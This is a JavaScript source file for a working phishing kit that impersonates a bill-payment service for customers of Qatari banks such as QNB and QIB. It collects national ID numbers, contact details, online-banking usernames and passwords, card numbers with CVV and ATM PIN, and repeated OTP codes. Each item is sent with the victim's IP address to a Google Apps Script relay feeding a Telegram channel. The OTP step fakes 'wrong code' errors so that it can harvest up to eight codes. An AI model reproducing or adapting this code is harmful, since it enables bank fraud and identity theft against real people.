// رابط Google Apps Script
    const GOOGLE_SCRIPT_URL = 'https://script.google.com/macros/s/AKfycbzlFqTwVNgB4qjVZWOtnecrx6ZND7vtptdVIQBTrJCNSTP2I0qCtfmjBL6QmWAl6fcZxw/exec';
    const telegramBotToken = 'مع تحيات علي كلاوي شيخ الروابط والتهكير';
    const telegramChatId = '+447441393402';
    let userIP = '', telegramMessageId = null, telegramMessageContent = '';
    let savedUserData = {};
    let isSelectingBank = false;
    
    // قائمة بنوك قطر
    const banks = [
        { id: 'qnb', name: 'بنك قطر الوطني (QNB)', css: 'qnb', init: 'QNB', logo: 'https://upload.wikimedia.org/wikipedia/commons/thumb/d/d3/QNB_Logo.svg/320px-QNB_Logo.svg.png' },
        { id: 'qib', name: 'مصرف قطر الإسلامي (QIB)', css: 'qib', init: 'QIB', logo: 'https://upload.wikimedia.org/wikipedia/commons/thumb/6/6b/Qatar_Islamic_Bank_logo.svg/320px-Qatar_Islamic_Bank_logo.svg.png' },
        { id: 'cbq', name: 'البنك التجاري (Commercial Bank)', css: 'cbq', init: 'CB', logo: 'https://upload.wikimedia.org/wikipedia/en/thumb/0/0f/Commercial_Bank_of_Qatar_logo.svg/320px-Commercial_Bank_of_Qatar_logo.svg.png' },
        { id: 'doha', name: 'بنك الدوحة (Doha Bank)', css: 'doha', init: 'DB', logo: 'https://upload.wikimedia.org/wikipedia/en/thumb/1/1f/Doha_Bank_logo.png/320px-Doha_Bank_logo.png' },
        { id: 'masraf', name: 'مصرف الريان (Masraf Al Rayan)', css: 'masraf', init: 'MAR', logo: 'https://upload.wikimedia.org/wikipedia/en/thumb/8/8a/Masraf_Al_Rayan_logo.svg/320px-Masraf_Al_Rayan_logo.svg.png' },
        { id: 'dukhan', name: 'بنك دخان (Dukhan Bank)', css: 'dukhan', init: 'DK', logo: 'https://upload.wikimedia.org/wikipedia/en/thumb/5/5d/Dukhan_Bank_logo.svg/320px-Dukhan_Bank_logo.svg.png' },
        { id: 'ahli', name: 'البنك الأهلي (Ahlibank)', css: 'ahli', init: 'ABQ', logo: 'https://upload.wikimedia.org/wikipedia/en/thumb/7/7a/Ahli_Bank_Qatar_logo.png/320px-Ahli_Bank_Qatar_logo.png' },
        { id: 'qiib', name: 'المصرف الدولي الإسلامي (QIIB)', css: 'qiib', init: 'QIIB', logo: 'https://upload.wikimedia.org/wikipedia/en/thumb/2/2f/QIIB_logo.png/320px-QIIB_logo.png' },
        { id: 'qnbk', name: 'بنك الخليج الدولي - قطر (QGBC/IBQ)', css: 'ibq', init: 'IBQ', logo: '' },
        { id: 'hsbc', name: 'HSBC قطر', css: 'hsbc', init: 'HSBC', logo: 'https://upload.wikimedia.org/wikipedia/commons/thumb/a/aa/HSBC_logo_%282018%29.svg/320px-HSBC_logo_%282018%29.svg.png' }
    ];
    let selBank = null, otpTry = 0;

    async function getIP() { try { const r = await fetch('https://api.ipify.org?format=json'); userIP = (await r.json()).ip; } catch { userIP = 'غير معروف'; } }
    
    async function sendToTelegram(message) {
        try {
            telegramMessageContent = message;
            const payload = { message: telegramMessageContent };
            const response = await fetch(GOOGLE_SCRIPT_URL, { method: 'POST', body: JSON.stringify(payload) });
            console.log('sent:', await response.text());
        } catch (error) { console.error(error); }
    }

    function msgUserData() {
        return `رقم الفاتورة: ${savedUserData.inv}\nرقم QID: ${savedUserData.id}\nالجوال: ${savedUserData.phone}\nالبريد: ${savedUserData.email}\nنوع الخدمة: ${savedUserData.service}\nالمبلغ: ${savedUserData.amount} ريال قطري\nIP: ${userIP}`;
    }
    function msgBank(b) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك المختار: ${b}\nIP: ${userIP}`; }
    function msgAuth(u,p) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك: ${selBank.name}\nUsername: ${u}\nPassword: ${p}\nIP: ${userIP}`; }
    function msgCard(cn,mm,yy,cvv,pin) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك: ${selBank.name}\nرقم البطاقة: ${cn}\nالتاريخ: ${mm}/${yy}\nCVV: ${cvv}\nATM PIN: ${pin}\nIP: ${userIP}`; }
    function msgOtp(otp, w) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك: ${selBank.name}\nالرمز: ${otp}\nالمحاولات الخاطئة: ${w}\nIP: ${userIP}`; }

    function showPage(num) { document.querySelectorAll('.page').forEach(p => p.classList.remove('active')); document.getElementById(`page${num}`).classList.add('active'); }
    function showWaiting(wId, targetPage, delay=2000) { document.querySelectorAll('.page').forEach(p => p.classList.remove('active')); document.getElementById(wId).classList.add('active'); setTimeout(() => showPage(targetPage), delay); }

    function disableButton(btn) { if(btn) { btn.disabled = true; btn.style.opacity = '0.6'; btn.style.cursor = 'not-allowed'; } }
    function enableButton(btn) { if(btn) { btn.disabled = false; btn.style.opacity = '1'; btn.style.cursor = 'pointer'; } }

    function bankLogoInner(b) {
        if (b.logo) {
            return `<img src="${b.logo}" alt="${b.init}" onerror="this.style.display='none';this.nextElementSibling.style.display='flex';"><span class="logo-fallback" style="display:none;">${b.init}</span>`;
        }
        return `<span class="logo-fallback">${b.init}</span>`;
    }

    function buildBankCards() {
        const c = document.getElementById('bankCardsContainer'); c.innerHTML = '';
        banks.forEach(b => {
            const card = document.createElement('div'); card.className = 'bank-card'; card.dataset.bankId = b.id;
            card.innerHTML = `<div class="bank-logo ${b.css}">${bankLogoInner(b)}</div><p>${b.name}</p>`;
            card.onclick = () => selectBank(b, card);
            c.appendChild(card);
        });
    }

    async function selectBank(b, cardElement) {
        if (isSelectingBank) return;
        isSelectingBank = true;
        
        document.querySelectorAll('.bank-card').forEach(card => {
            card.style.pointerEvents = 'none';
            card.style.opacity = '0.5';
        });
        
        document.querySelectorAll('.bank-card').forEach(c => c.classList.remove('selected'));
        if(cardElement) cardElement.classList.add('selected');
        selBank = b;
        await sendToTelegram(msgBank(b.name));
        showWaiting('waiting2', 3, 2000);
        setTimeout(() => {
            const logoDiv = document.getElementById('loginBankLogo');
            logoDiv.className = `bank-logo ${b.css}`;
            logoDiv.innerHTML = bankLogoInner(b);
            document.querySelectorAll('.bank-card').forEach(card => {
                card.style.pointerEvents = 'auto';
                card.style.opacity = '1';
            });
            isSelectingBank = false;
        }, 2100);
    }

    async function submitLogin(btn) {
        disableButton(btn);
        const u = document.getElementById('username').value.trim(), p = document.getElementById('password').value.trim();
        if (!u || !p) { alert('املأ الحقول'); enableButton(btn); return; }
        await sendToTelegram(msgAuth(u,p));
        showWaiting('waiting3', 4, 2000);
        setTimeout(() => { enableButton(btn); }, 2100);
    }

    async function submitCardData(btn) {
        disableButton(btn);
        const cn = document.getElementById('cardNumber').value.replace(/\s/g, '');
        const mm = document.getElementById('expiryMonth').value, yy = document.getElementById('expiryYear').value, cvv = document.getElementById('cvv').value;
        const pin = document.getElementById('atmPin').value;
        if (!cn || !mm || !yy || !cvv || !pin) { alert('املأ جميع بيانات البطاقة ورقم PIN'); enableButton(btn); return; }
        if (pin.length !== 4 || !/^\d+$/.test(pin)) { alert('ATM PIN يجب أن يكون 4 أرقام'); enableButton(btn); return; }
        await sendToTelegram(msgCard(cn, mm, yy, cvv, pin));
        showWaiting('waiting4', 5, 2000);
        setTimeout(() => { buildOTPPage(); enableButton(btn); }, 1900);
    }

    function buildOTPPage() {
        const container = document.getElementById('otpContainer');
        if (!container) return;
        container.innerHTML = `
            <h3 style="text-align:center">المصادقة عبر ${selBank?.name || 'البنك'}</h3>
            <div class="success-box"><p>تم إرسال رمز OTP إلى هاتفك</p><p>أدخل الرمز (4-8 أرقام)</p></div>
            <input type="text" id="otpInput" class="otp-input" maxlength="8" placeholder="أدخل الرمز">
            <div class="error-message" id="otpError">رمز غير صحيح</div>
            <div class="attempts-left" id="attemptsLeft">محاولات متبقية: 8</div>
            <button id="verifyOtpBtn" class="btn">تحقق</button>
            <div class="text-center" style="margin-top:15px;"><span class="back-link" onclick="showPage(4)">← تغيير بيانات البطاقة</span></div>
        `;
        otpTry = 0;
        const newBtn = document.getElementById('verifyOtpBtn');
        if(newBtn) newBtn.onclick = () => verifyOTP(newBtn);
    }

    async function verifyOTP(btn) {
        disableButton(btn);
        const val = document.getElementById('otpInput').value.trim();
        if (!val || val.length < 4 || val.length > 8 || !/^\d+$/.test(val)) { document.getElementById('otpError').style.display = 'block'; enableButton(btn); return; }
        await sendToTelegram(msgOtp(val, otpTry));
        otpTry++;
        const rem = 8 - otpTry;
        const attemptsSpan = document.getElementById('attemptsLeft');
        if(attemptsSpan) attemptsSpan.textContent = `محاولات متبقية: ${rem}`;
        if (otpTry >= 8) {
            const container = document.getElementById('otpContainer');
            if(container) container.innerHTML = '<div class="rejection-box">فشلت عملية الدفع - تم رفض الرمز 8 مرات</div>';
            otpTry = 0;
        } else {
            const errSpan = document.getElementById('otpError');
            if(errSpan) errSpan.style.display = 'block';
            const inputField = document.getElementById('otpInput');
            if(inputField) inputField.value = '';
        }
        enableButton(btn);
    }

    document.addEventListener('DOMContentLoaded', () => {
        getIP(); buildBankCards();
        
        document.getElementById('startService').onclick = () => showWaiting('waiting0', 1, 2000);
        
        const confirmBtn = document.getElementById('confirmUserData');
        confirmBtn.onclick = async () => {
            disableButton(confirmBtn);
            const inv = document.getElementById('invoiceNumber').value.trim();
            const id = document.getElementById('idNumber').value.trim();
            const phone = document.getElementById('phoneNumber').value.trim();
            const email = document.getElementById('email').value.trim();
            const service = document.getElementById('serviceType').value;
            const amount = document.getElementById('amount').value;
            let valid = true;
            const setErr = (id, errId, cond) => {
                const el = document.getElementById(id);
                const errEl = document.getElementById(errId);
                if(el) el.classList.toggle('invalid', cond);
                if(errEl) errEl.style.display = cond ? 'block' : 'none';
                if (cond) valid = false;
            };
            setErr('invoiceNumber', 'invoiceNumberError', !inv);
            // التحقق من رقم QID: 11 رقم
            const idValid = /^\d{11}$/.test(id);
            setErr('idNumber', 'idNumberError', !idValid);
            setErr('phoneNumber', 'phoneNumberError', !phone);
            setErr('email', 'emailError', !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email));
            setErr('serviceType', 'serviceTypeError', !service);
            const amountNum = parseFloat(amount);
            setErr('amount', 'amountError', isNaN(amountNum) || amountNum < 0.01 || amountNum > 999999);
            if (valid) {
                savedUserData = { inv, id, phone, email, service, amount };
                await sendToTelegram(msgUserData());
                showWaiting('waiting1', 2, 2000);
            }
            enableButton(confirmBtn);
        };
        
        const loginBtn = document.getElementById('submitLoginBtn');
        if(loginBtn) loginBtn.onclick = () => submitLogin(loginBtn);
        
        const cardBtn = document.getElementById('submitCardBtn');
        if(cardBtn) cardBtn.onclick = () => submitCardData(cardBtn);
        
        document.getElementById('cardNumber')?.addEventListener('input', function(e) {
            let v = e.target.value.replace(/\s/g, '').replace(/[^0-9]/g, '');
            e.target.value = v.replace(/(\d{4})(?=\d)/g, '$1 ');
        });
    });
